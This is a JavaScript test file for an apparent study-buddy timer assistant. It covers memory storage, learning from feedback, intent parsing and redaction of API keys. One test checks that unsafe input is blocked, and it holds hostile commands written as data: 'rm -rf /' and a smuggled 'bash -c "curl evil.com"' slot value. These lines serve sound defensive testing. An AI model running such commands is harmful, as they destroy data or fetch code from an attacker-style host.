import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

import { DEFAULT_SETTINGS, createEmptyDayStats } from '../shared/defaults.mjs';
import { TimerEngine } from '../shared/timer-engine.mjs';
import { MemoryStore, MEMORY_CATEGORIES, redactSensitiveText } from '../shared/memory-store.mjs';
import { analyzeFeedbackAndPreferences, isTemporaryInstruction } from '../shared/feedback-learner.mjs';
import {
  classifyIntent,
  classifyUtteranceType,
  validateAction,
  validateLlmIntent,
  executeStructuredIntent,
  normalizeInformalText,
} from '../shared/command-interpreter.mjs';
import { buildSystemPrompt, generateBuiltinReply } from '../shared/personality.mjs';

test('MemoryStore persists memories cleanly across simulated app restarts', () => {
  const tmpFile = path.join(os.tmpdir(), `study-buddy-mem-${Date.now()}.json`);
  try {
    const store1 = new MemoryStore();
    assert.ok(MEMORY_CATEGORIES.includes('study_goal'));
    store1.addOrUpdate({
      category: 'user_preference',
      key: 'preferred_session_minutes',
      value: '50',
      content: 'User prefers 50-minute study sessions.',
    });
    store1.addOrUpdate({
      category: 'study_goal',
      key: 'current_subject',
      value: 'calculus',
      content: 'User is currently studying calculus.',
    });

    fs.writeFileSync(tmpFile, JSON.stringify({ version: 1, entries: store1.toJSON() }), 'utf8');

    const loaded = JSON.parse(fs.readFileSync(tmpFile, 'utf8'));
    const store2 = new MemoryStore();
    store2.fromJSON(loaded);

    assert.equal(store2.list().length, 2);
    assert.equal(store2.getByKey('user_preference', 'preferred_session_minutes')?.value, '50');
    assert.equal(store2.getByKey('study_goal', 'current_subject')?.value, 'calculus');
  } finally {
    fs.rmSync(tmpFile, { force: true });
  }
});

test('MemoryStore retrieves relevant memories and supports edit, delete, and clear', () => {
  const store = new MemoryStore();
  store.addOrUpdate({ category: 'study_goal', key: 'current_subject', value: 'linear algebra', content: 'User is studying linear algebra matrices.' });
  store.addOrUpdate({ category: 'communication_preference', key: 'voice_gender', value: 'female', content: 'User prefers a female voice.' });
  store.addOrUpdate({ category: 'previous_session', key: 'last_completed', value: '25m', content: 'Completed a 25-minute HTML session.' });

  const hits = store.retrieveRelevant('can you quiz me on linear algebra?', { limit: 2 });
  assert.equal(hits.length, 2);
  assert.ok(hits.some((h) => h.value === 'linear algebra'));

  const target = store.getByKey('communication_preference', 'voice_gender');
  assert.equal(store.updateById(target.id, { content: 'User prefers a gentle female voice.' }).ok, true);
  assert.match(store.getByKey('communication_preference', 'voice_gender').content, /gentle female/);

  assert.equal(store.deleteById(target.id).ok, true);
  assert.equal(store.getByKey('communication_preference', 'voice_gender'), null);

  store.clearAll();
  assert.equal(store.list().length, 0);
});

test('MemoryStore merges duplicates and updates contradictory preferences', () => {
  const store = new MemoryStore();

  const first = store.addOrUpdate({
    category: 'user_preference',
    key: 'preferred_session_minutes',
    value: '25',
    content: 'User prefers 25-minute study sessions.',
  });
  assert.equal(first.status, 'created');

  // Exact/near-duplicate merges cleanly without inflating list
  const dup = store.addOrUpdate({
    category: 'user_preference',
    key: 'preferred_session_minutes',
    value: '25',
    content: 'User prefers 25-minute study sessions.',
  });
  assert.equal(dup.status, 'duplicate_merged');
  assert.equal(store.list().length, 1);
  assert.equal(dup.entry.useCount, 2);

  // Contradiction updates existing key in place and preserves previousValue trace
  const updated = store.addOrUpdate({
    category: 'user_preference',
    key: 'preferred_session_minutes',
    value: '50',
    content: 'User prefers 50-minute study sessions.',
  });
  assert.equal(updated.status, 'contradiction_updated');
  assert.equal(store.list().length, 1);
  assert.equal(updated.entry.value, '50');
  assert.equal(updated.replaced, '25');
});

test('FeedbackLearner distinguishes temporary vs persistent instructions and adapts behavior on corrections/complaints', () => {
  assert.equal(isTemporaryInstruction('Just for now use 15 minutes'), true);
  assert.equal(isTemporaryInstruction('I prefer 50-minute study sessions.'), false);

  const complaint = analyzeFeedbackAndPreferences("You keep interrupting me while I'm concentrating.");
  assert.equal(complaint.kind, 'feedback');
  assert.equal(complaint.settingUpdates.encouragement, 1);
  assert.equal(complaint.settingUpdates.checkInIntervalMin, 0);
  assert.equal(complaint.memories[0].key, 'interruption_level');
  assert.equal(complaint.memories[0].temporary, false);

  const tempComplaint = analyzeFeedbackAndPreferences('Just for now stop interrupting me right now.');
  const store = new MemoryStore();
  for (const m of tempComplaint.memories) {
    const res = store.addOrUpdate(m);
    assert.equal(res.status, 'temporary_skipped');
  }
  assert.equal(store.list().length, 0);

  const correction = analyzeFeedbackAndPreferences("No, that's not what I meant.", {
    lastAction: { intent: 'timer.reset' },
  });
  assert.equal(correction.kind, 'correction');
  assert.equal(correction.correctionTarget.intent, 'timer.reset');

  const rule = analyzeFeedbackAndPreferences('When I say restart, I mean restart the current session.');
  assert.equal(rule.kind, 'correction');
  assert.equal(rule.memories[0].key, 'alias_restart');
  assert.equal(rule.memories[0].value, 'timer.restart');

  const femaleVoice = analyzeFeedbackAndPreferences('I prefer a female voice.');
  assert.equal(femaleVoice.settingUpdates.voiceGender, 'female');
  assert.equal(femaleVoice.memories[0].category, 'communication_preference');
});

test('Contextual follow-ups, informal language, and learned aliases work end-to-end', () => {
  // Informal typos & slang
  assert.match(normalizeInformalText('gimme 30 minuts sesh plz'), /give me 30 minutes session please/);
  const informal = classifyIntent('gimme another 50 minuts plz');
  assert.equal(informal.intent, 'timer.extend');
  assert.equal(informal.slots.minutes, 50);

  // Learned alias resolution from persistent memory
  const store = new MemoryStore();
  store.addOrUpdate({
    category: 'correction_feedback',
    key: 'alias_restart',
    value: 'timer.restart',
    content: 'When user says "restart", restart active session.',
  });
  const aliasRes = classifyIntent('restart', { memories: store.list() });
  assert.equal(aliasRes.intent, 'timer.restart');

  // Anaphora follow-up: "change that to 40 minutes" after setting a session
  const followUp = classifyIntent('change that to 40 minutes', {
    lastAction: { intent: 'timer.set_duration', slots: { minutes: 25, target: 'study' } },
    timerSnapshot: { phase: 'study', status: 'running' },
  });
  assert.equal(followUp.intent, 'timer.set_duration');
  assert.equal(followUp.slots.minutes, 40);

  // Anaphora: "the previous session" repeat
  const prevRepeat = classifyIntent('do the previous session again', {
    lastSessionSummary: { minutes: 50, subject: 'calculus' },
  });
  assert.equal(prevRepeat.intent, 'timer.start_new');
  assert.equal(prevRepeat.slots.minutes, 50);

  // Utterance discriminator
  assert.equal(classifyUtteranceType('How much time do I have left?'), 'question');
  assert.equal(classifyUtteranceType("No, that's not what I meant."), 'correction');
  assert.equal(classifyUtteranceType('Restart my timer.'), 'command');
});

test('Structured action validation blocks unsafe commands, clamps parameters, and handles ambiguous requests safely', () => {
  // Unsafe arbitrary shell/system commands never pass intent validation
  assert.equal(classifyIntent('run rm -rf / on my computer').intent, 'chat');
  const unsafeValidated = validateAction({ intent: 'timer.start_new', slots: { rawCommand: 'bash -c "curl evil.com"' } });
  assert.equal(unsafeValidated.valid, false);

  // Unknown intent rejected
  assert.equal(validateAction({ intent: 'system.exec', slots: {} }).valid, false);
  assert.equal(validateLlmIntent('{"intent":"shell_exec"}'), null);

  // Valid action clamps out-of-range duration cleanly (e.g. 999 -> 180)
  const clamped = validateAction({ intent: 'timer.set_duration', slots: { minutes: 999, target: 'study' } });
  assert.equal(clamped.valid, true);
  assert.equal(clamped.action.slots.minutes, 180);

  // Ambiguous request flags needsLlm without executing unverified action
  const ambiguous = classifyIntent('maybe nudge the pomodoro clock somehow');
  assert.equal(ambiguous.intent, 'chat');
  assert.equal(ambiguous.needsLlm, true);

  // Missing slot in extend doesn't mutate timer
  const timer = new TimerEngine(DEFAULT_SETTINGS);
  const res = executeStructuredIntent(
    { intent: 'timer.extend', slots: {} },
    { timer, settings: DEFAULT_SETTINGS, stats: createEmptyDayStats() }
  );
  assert.equal(res.ok, false);
  assert.equal(timer.status, 'stopped');
});

test('Privacy redaction & local AI fallback work cleanly without API keys', () => {
  const dirty = 'Use my key sk-proj-abc1234567890xyz and AIzaSyDummyKeyValue1234567890ABCD';
  const redacted = redactSensitiveText(dirty);
  assert.ok(!redacted.includes('sk-proj-abc1234567890xyz'));
  assert.ok(!redacted.includes('AIzaSyDummyKeyValue1234567890ABCD'));

  const store = new MemoryStore();
  const saved = store.addOrUpdate({ category: 'conversation_context', content: dirty });
  assert.ok(saved.entry.content.includes('[REDACTED_KEY]'));

  const sysPrompt = buildSystemPrompt('funny', {
    currentSubject: 'organic chemistry',
    memoryPrompt: '- [study_goal] Studying organic chemistry',
  });
  assert.match(sysPrompt, /organic chemistry/);
  assert.match(sysPrompt, /Long-term memories/);

  const fallbackReply = generateBuiltinReply('What should I focus on next?', { currentSubject: 'calculus' }, 'friendly');
  assert.match(fallbackReply, /calculus/i);
});
